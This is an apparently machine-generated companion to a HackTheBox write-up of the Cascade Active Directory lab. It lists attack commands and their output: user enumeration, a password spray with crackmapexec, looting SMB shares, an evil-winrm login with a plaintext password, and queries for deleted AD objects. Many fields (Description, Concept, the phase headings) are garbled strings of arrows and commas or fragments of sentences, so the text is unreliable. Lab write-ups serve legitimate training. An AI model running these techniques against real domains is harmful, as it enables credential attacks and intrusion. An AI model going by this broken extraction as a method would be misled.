# Cascade - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A762AA43F96F31F`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Cascade/cascade-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Cascade/cascade-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

→ , → , , → , → , → , → , → , → → , , → , → , → , →

## Concept

→ , → , , → , → , → , → , → , → → , , → , → , → , →

## Objective

Reproduce the documented solution for Cascade - Write-up and recover the flag.

## Prerequisites

- → ,

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Install tools used in this WU on BlackArch Linux:
- will be able to find info about users but will fail for anything else.
- 2020-08-06
- tive.

## Tools

nmap, python, file, john, radare2, smbclient, crackmapexec, evil-winrm

## Phases

### analysis: Install tools used in this WU on BlackArch Linux:

→ ,

**Expected:** $ sudo pacman -S nmap
enum4linux crackmapexec openldap smbclient dos2unix ctf-party
metasploit evil-winrm dbeaver

### analysis: will be able to find info about users but will fail for anything else.

, → → ,

**Expected:** $ enum4linux -a {target_ip}
...
=============================
|
Users on {target_ip}
|
=============================
index: 0xee0 RID: 0x464 acb: 0x00000214 Account: a.turnbull
Name: Adrian Turnbull
Desc:
(null)
...
index: 0xebc RID: 0x452 acb: 0x00000210 Account: arksvc Name: ArkSvc
Desc: (null)
index: 0xee4 RID: 0x468 acb: 0x00000211 Account: b.hanson
Name: Ben Hanson
Desc:
(null)

### analysis: 2020-08-06

→ , → , , → , → , → , → , → , → → , , → , → , → , →

**Expected:** index: 0xee7 RID: 0x46a acb: 0x00000210 Account: BackupSvc
Name: BackupSvc Desc: (null)
index: 0xdeb RID: 0x1f5 acb: 0x00000215 Account: CascGuest
Name: (null)
Desc: Built-in
account for guest access to the computer/domain
...
index: 0xee5 RID: 0x469 acb: 0x00000210 Account: d.burman
Name: David Burman
Desc:
(null)
...
index: 0xee3 RID: 0x467 acb: 0x00000211 Account: e.crowe
Name: Edward Crowe
Desc:
(null)
...
index: 0xeec RID: 0x46f acb: 0x00000211 Account: i.croft
Name: Ian Croft Desc: (null)
index: 0xeeb RID: 0x46e acb: 0x00000210 Account: j.allen
Name: Joseph Allen
Desc:
(null)
...
index: 0xede RID: 0x462 acb: 0x00000210 Account: j.goodhand
Name: John Goodhand
Desc:
(null)
...
index: 0xed7 RID: 0x45c acb: 0x00000210 Account: j.wakefield
Name: James Wakefield
Desc:
(null)
...
index: 0xeca RID: 0x455 acb: 0x00000210 Account: r.thompson
Name: Ryan Thompson
Desc:
(null)
...
index: 0xedd RID: 0x461 acb: 0x00000210 Account: s.hickson
Name: Stephanie Hickson Desc:
(null)
...
index: 0xebd RID: 0x453 acb: 0x00000210 Account: s.smith
Name: Steve Smith
Desc:
(null)
...
index: 0xed2 RID: 0x457 acb: 0x00000210 Account: util
Name: Util
Desc: (null)
...
[+] Getting local group memberships:
Gr

### analysis: tive.

, → , → , → , → , → → , → , → , → , → , → , → , , → , → , → , →

**Expected:** $ cme smb -u users.txt -p users.txt --continue-on-success --no-bruteforce -d CASCADE
{target_ip}
...
SMB
{target_ip}
445
CASC-DC1
[*] Windows 6.1 Build 7601 (name:CASC-DC1)
(domain:CASCADE) (signing:True) (SMBv1:False)
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\CascGuest:CascGuest
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\arksvc:arksvc
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\s.smith:s.smith
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\r.thompson:r.thompson
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\util:util STATUS_LOGON_FAILURE
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\j.wakefield:j.wakefield
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\s.hickson:s.hickson
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\j.goodhand:j.goodhand
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\a.turnbull:a.turnbull
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\e.crowe:e.crowe
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASCADE\b.hanson:b.hanson
STATUS_LOGON_FAILURE
...
SMB
{target_ip}
445
CASC-DC1
[-] CASC

### analysis: ) contains:

→ , , → , → , →

**Expected:** From:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa Steve Smith
To:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa IT (Internal)
Sent:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa 14 June 2018 14:07
Subject:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa Meeting Notes
...
For anyone that missed yesterday's meeting (I'm looking at you Ben). Main points are below:
...
-- New production network will be going live on Wednesday so keep an eye out for any issues.
-- We will be using a temporary account to perform all tasks related to the network migration
and this account will be deleted at the end of 2018 once the migration is complete. This
...
will allow us to identify actions related to the migration in security logs etc. Username
...
is TempAdmin (password is the same as the normal admin account password).
...
-- The winner of the Best GPO competition will be announced on Friday so get your submissions
in soon.
...
Steve

### analysis: group.

→ ,

**Expected:** 1/10/2018 15:43 [MAIN_THREAD]
** STARTING - ARK AD RECYCLE BIN MANAGER v1.2.2 **
1/10/2018 15:43 [MAIN_THREAD]
Validating settings...
1/10/2018 15:43 [MAIN_THREAD]
Error: Access is denied
1/10/2018 15:43 [MAIN_THREAD]
Exiting with error code 5
2/10/2018 15:56 [MAIN_THREAD]
** STARTING - ARK AD RECYCLE BIN MANAGER v1.2.2 **
2/10/2018 15:56 [MAIN_THREAD]
Validating settings...
2/10/2018 15:56 [MAIN_THREAD]
Running as user CASCADE\ArkSvc
2/10/2018 15:56 [MAIN_THREAD]
Moving object to AD recycle bin
CN=Test,OU=Users,OU=UK,DC=cascade,DC=local

### analysis: found in there:

, →

```python
#This isn't a powerview command, it's a feature from the AD management powershell module
of Microsoft
```

**Expected:** #You need to be in the "AD Recycle Bin" group of the AD to list the deleted AD objects
Get-ADObject
-filter 'isDeleted -eq
$true
' -includeDeletedObjects -Properties *

### analysis: :

, → , →

**Expected:** $ smbclient -U 'r.thompson' '\\{target_ip}\NETLOGON\'
Enter WORKGROUP\r.thompson's password:
Try "help" to get a list of possible commands.
smb: \> ls
.
D
0 Wed Jan 15 22:50:33 2020
..
D
0 Wed Jan 15 22:50:33 2020
MapAuditDrive.vbs
A
258 Wed Jan 15 22:50:15 2020
MapDataDrive.vbs
A
255 Wed Jan 15 22:51:03 2020
...
13106687 blocks of size 4096. 7796708 blocks available
smb: \> prompt OFF
smb: \> mget *
getting file \MapAuditDrive.vbs of size 258 as MapAuditDrive.vbs (2,9 KiloBytes/sec) (average
2,9 KiloBytes/sec)
...
getting file \MapDataDrive.vbs of size 255 as MapDataDrive.vbs (3,2 KiloBytes/sec) (average
3,0 KiloBytes/sec)

### analysis: is often a great place to find password of service accounts used in install scripts:

, → → , → , → , → , → , → , → , → , → , , → , → , → , → , → , → , → , → → , → ,

**Expected:** $ smbclient -U 'r.thompson' '\\{target_ip}\SYSVOL\'
Enter WORKGROUP\r.thompson's password:
Try "help" to get a list of possible commands.
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
NT_STATUS_ACCESS_DENIED listing \cascade.local\DfsrPrivate\*
getting file \cascade.local\Policies\{2906D621-7B58-40F1-AA47-4ED2AEF29484}\GPT.INI of size 59
as GPT.INI (0,7 KiloBytes/sec) (average 0,7 KiloBytes/sec)
...
getting file \cascade.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\GPT.INI of size 23
as GPT.INI (0,3 KiloBytes/sec) (average 0,5 KiloBytes/sec)
...
getting file
\cascade.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Microsoft\Windows
...
NT\SecEdit\GptTmpl.inf of size 1248 as GptTmpl.inf (15,6 KiloBytes/sec) (average 5,5
...
KiloBytes/sec)
...
getting file
\cascade.local\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Registry.pol of
...
size 2790 as Registry.pol (34,1 KiloBytes/sec) (average 12,7 KiloBytes/sec)
...
getting file \cascade.local\Policies\{322FEA29-156D-4476-8A06-1935A3525C1C}\GPO.cmt of size 24
as GPO.cmt (0,3 KiloBytes/sec) (average 10,2 KiloBytes/sec)
...
getting file \cascade.local\Policies\{322FEA29-156D-4476-8A06-1935A3525C1C

### analysis: IT

→ ,

**Expected:** $ evil-winrm -u 'r.thompson' -p 'rY4n5eva' -i {target_ip}
...
Evil-WinRM shell v2.3
...
Info: Establishing connection to remote endpoint
...
Error: An error of type WinRM::WinRMAuthorizationError happened, message is
WinRM::WinRMAuthorizationError
...
Error: Exiting with code 1

### analysis: .

→ , , →

**Expected:** $ smbclient -U 's.smith' '\\{target_ip}\Audit$\'
Enter WORKGROUP\s.smith's password:
Try "help" to get a list of possible commands.
smb: \> ls
.
D
0 Wed Jan 29 19:01:26 2020
..
D
0 Wed Jan 29 19:01:26 2020
CascAudit.exe
A
13312 Tue Jan 28 22:46:51 2020
CascCrypto.dll
A
12288 Wed Jan 29 19:00:20 2020
DB
D
0 Tue Jan 28 22:40:59 2020
RunAudit.bat
A
45 Wed Jan 29 00:29:47 2020
System.Data.SQLite.dll
A
363520 Sun Oct 27 07:38:36 2019
System.Data.SQLite.EF6.dll
A
186880 Sun Oct 27 07:38:38 2019
x64
D
0 Sun Jan 26 23:25:27 2020
x86
D
0 Sun Jan 26 23:25:27 2020
...
13106687 blocks of size 4096. 7795108 blocks available
smb: \> mget RunAudit.bat
Get file RunAudit.bat? y
getting file \RunAudit.bat of size 45 as RunAudit.bat (0,5 KiloBytes/sec) (average 0,5
KiloBytes/sec)
...
smb: \> prompt OFF
smb: \> cd DB
lsmb: \DB\> ls
.
D
0 Tue Jan 28 22:40:59 2020
..
D
0 Tue Jan 28 22:40:59 2020
Audit.db
A
24576 Tue Jan 28 22:39:24 2020
...
13106687 blocks of size 4096. 7795366 blocks available
smb: \DB\> mget Audit.db
getting file \DB\Audit.db of size 24576 as Audit.db (150,0 KiloBytes/sec) (average 99,4
KiloBytes/sec)
...
smb: \DB\>
...
RunAudit.bat

### analysis: domain:

→ ,

**Expected:** -ADObject -
'isDeleted -
$true -
name -
"Deleted Objects"'
Get
filter
eq
and
ne
-includeDeletedObjects

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Cascade/cascade-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Cascade/cascade-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
